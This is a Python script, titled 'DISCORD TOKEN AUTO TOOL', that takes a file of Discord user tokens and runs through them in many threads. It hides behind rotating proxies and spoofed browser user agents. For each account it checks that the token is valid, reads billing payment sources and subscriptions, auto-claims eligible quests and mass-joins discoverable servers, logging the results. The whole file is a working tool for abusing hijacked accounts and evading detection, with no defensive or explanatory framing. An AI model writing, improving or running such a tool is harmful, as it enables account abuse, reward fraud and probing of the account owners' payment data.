import requests
import random
import time
import threading
import json
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import os

TOKENS_FILE = "tokens.txt"
PROXIES_FILE = "proxies.txt"
SUCCESS_FILE = "auto_results_success.txt"
FAILED_FILE = "auto_results_failed.txt"

def load_tokens():
    with open(TOKENS_FILE, "r") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def load_proxies():
    if not os.path.exists(PROXIES_FILE):
        return []
    with open(PROXIES_FILE, "r") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

TOKENS = load_tokens()
PROXIES = load_proxies()

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.1 Safari/605.1.15"
]

DISCORD_DISCOVER_SERVERS = [
    "discord-developers",
    "discord-testers",
    "discord-events",
    "gaming-community",
    "anime-club",
    "music-lounge",
    "programming-hub",
    "art-community"
]

class TokenAutoTool:
    def __init__(self, tokens, proxies=None, threads=10):
        self.tokens = tokens
        self.proxies = proxies or []
        self.threads = min(threads, len(tokens))
        self.results = []
        self.lock = threading.Lock()
    
    def get_proxy(self):
        if self.proxies:
            proxy_str = random.choice(self.proxies)
            return {"http": proxy_str, "https": proxy_str}
        return None
    
    def get_headers(self, token):
        return {
            "Authorization": token,
            "User-Agent": random.choice(USER_AGENTS),
            "Content-Type": "application/json",
            "Accept": "*/*",
            "Origin": "https://discord.com",
            "Referer": "https://discord.com/channels/@me"
        }
    
    def check_token_valid(self, token, proxy=None):
        headers = self.get_headers(token)
        session = requests.Session()
        if proxy:
            session.proxies = proxy
        
        try:
            r = session.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=10)
            if r.status_code == 200:
                data = r.json()
                return {"valid": True, "user_id": data.get("id"), "username": data.get("username")}
            return {"valid": False, "error": f"http_{r.status_code}"}
        except:
            return {"valid": False, "error": "network_error"}
    
    def go_to_billing_tab(self, token, proxy=None):
        headers = self.get_headers(token)
        session = requests.Session()
        if proxy:
            session.proxies = proxy
        
        results = {"billing_accessed": False, "payment_sources": 0, "subscriptions": []}
        
        try:
            r = session.get("https://discord.com/api/v9/users/@me/billing/payment-sources", headers=headers, timeout=10)
            if r.status_code == 200:
                sources = r.json()
                results["billing_accessed"] = True
                results["payment_sources"] = len(sources)
            
            r2 = session.get("https://discord.com/api/v9/users/@me/billing/subscriptions", headers=headers, timeout=10)
            if r2.status_code == 200:
                subs = r2.json()
                results["subscriptions"] = [{"id": s.get("id"), "plan": s.get("plan_id")} for s in subs]
        except:
            pass
        
        return results
    
    def claim_quests(self, token, proxy=None):
        headers = self.get_headers(token)
        session = requests.Session()
        if proxy:
            session.proxies = proxy
        
        results = {"quests_found": 0, "quests_claimed": 0, "claimed_list": []}
        
        try:
            r = session.get("https://discord.com/api/v9/users/@me/quests", headers=headers, timeout=10)
            if r.status_code == 200:
                quests = r.json()
                results["quests_found"] = len(quests)
                
                for quest in quests:
                    if quest.get("eligibility") == "ELIGIBLE":
                        quest_id = quest.get("id")
                        accept = session.post(f"https://discord.com/api/v9/quests/{quest_id}/accept", headers=headers, timeout=10)
                        if accept.status_code == 200:
                            time.sleep(0.5)
                            claim = session.post(f"https://discord.com/api/v9/quests/{quest_id}/claim", headers=headers, timeout=10)
                            if claim.status_code == 200:
                                results["quests_claimed"] += 1
                                results["claimed_list"].append(quest_id)
                        time.sleep(0.3)
        except:
            pass
        
        return results
    
    def join_discover_servers(self, token, proxy=None):
        headers = self.get_headers(token)
        session = requests.Session()
        if proxy:
            session.proxies = proxy
        
        results = {"servers_joined": 0, "joined_list": []}
        
        try:
            r = session.get("https://discord.com/api/v9/discoverable-guilds", headers=headers, timeout=10)
            if r.status_code == 200:
                discover_guilds = r.json()
                for guild in discover_guilds[:10]:
                    guild_id = guild.get("id")
                    invite_code = guild.get("vanity_url_code")
                    
                    if invite_code:
                        join = session.post(f"https://discord.com/api/v9/invites/{invite_code}", headers=headers, timeout=10)
                        if join.status_code == 200:
                            results["servers_joined"] += 1
                            results["joined_list"].append(guild.get("name", guild_id))
                        time.sleep(0.5)
            
            for server_code in DISCORD_DISCOVER_SERVERS[:5]:
                join = session.post(f"https://discord.com/api/v9/invites/{server_code}", headers=headers, timeout=10)
                if join.status_code == 200:
                    results["servers_joined"] += 1
                    results["joined_list"].append(server_code)
                time.sleep(0.3)
        except:
            pass
        
        return results
    
    def run_all_actions(self, token):
        short = token[:25]
        proxy = self.get_proxy() if self.proxies else None
        
        print(f"[*] Processing {short}...")
        
        valid_check = self.check_token_valid(token, proxy)
        if not valid_check["valid"]:
            with self.lock:
                self.results.append({
                    "token": short,
                    "success": False,
                    "error": valid_check.get("error", "invalid_token")
                })
                print(f"[-] {short} -> invalid token")
                with open(FAILED_FILE, "a") as f:
                    f.write(f"{datetime.now()} | {short} | invalid_token\n")
            return
        
        username = valid_check.get("username", "unknown")
        
        billing = self.go_to_billing_tab(token, proxy)
        quests = self.claim_quests(token, proxy)
        joins = self.join_discover_servers(token, proxy)
        
        with self.lock:
            result = {
                "token": short,
                "username": username,
                "success": True,
                "billing": billing,
                "quests": quests,
                "joins": joins
            }
            self.results.append(result)
            
            print(f"[+] {short} -> {username} | billing:{billing['billing_accessed']} | quests_claimed:{quests['quests_claimed']} | joined:{joins['servers_joined']}")
            
            with open(SUCCESS_FILE, "a") as f:
                f.write(f"{datetime.now()} | {short} | {username} | billing:{billing['billing_accessed']} | quests:{quests['quests_claimed']} | joins:{joins['servers_joined']}\n")
    
    def run(self):
        print(f"\n[+] Loading {len(self.tokens)} tokens")
        print(f"[+] Threads: {self.threads}")
        print(f"[+] Proxies: {len(self.proxies)} loaded")
        print("[+] Actions: billing_tab + claim_quests + join_discover_servers")
        print("[+] Starting...\n")
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = {executor.submit(self.run_all_actions, t): t for t in self.tokens}
            for f in as_completed(futures):
                pass
        
        self.print_stats()
        self.save_full_results()
    
    def print_stats(self):
        success = len([r for r in self.results if r.get("success")])
        failed = len([r for r in self.results if not r.get("success")])
        total_quests = sum([r.get("quests", {}).get("quests_claimed", 0) for r in self.results if r.get("success")])
        total_joins = sum([r.get("joins", {}).get("servers_joined", 0) for r in self.results if r.get("success")])
        
        print(f"\n=== FINAL STATS ===")
        print(f"Total tokens: {len(self.results)}")
        print(f"Valid tokens: {success}")
        print(f"Invalid tokens: {failed}")
        print(f"Total quests claimed: {total_quests}")
        print(f"Total servers joined: {total_joins}")
        print(f"\nSuccess file: {SUCCESS_FILE}")
        print(f"Failed file: {FAILED_FILE}")
    
    def save_full_results(self):
        filename = f"full_results_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, "w") as f:
            json.dump(self.results, f, indent=2)
        print(f"Full results saved to: {filename}")

if __name__ == "__main__":
    import threading
    
    print("=== DISCORD TOKEN AUTO TOOL ===")
    print("Actions:")
    print("  - Check token validity")
    print("  - Access billing tab")
    print("  - Claim eligible quests")
    print("  - Join discover servers")
    print(f"\nLoaded {len(TOKENS)} tokens from tokens.txt")
    
    use_proxies = input("Use proxies? (y/n): ").lower() == "y"
    if not use_proxies:
        PROXIES = []
    
    threads = int(input("Threads (default 10): ") or "10")
    
    tool = TokenAutoTool(
        tokens=TOKENS,
        proxies=PROXIES,
        threads=threads
    )
    tool.run()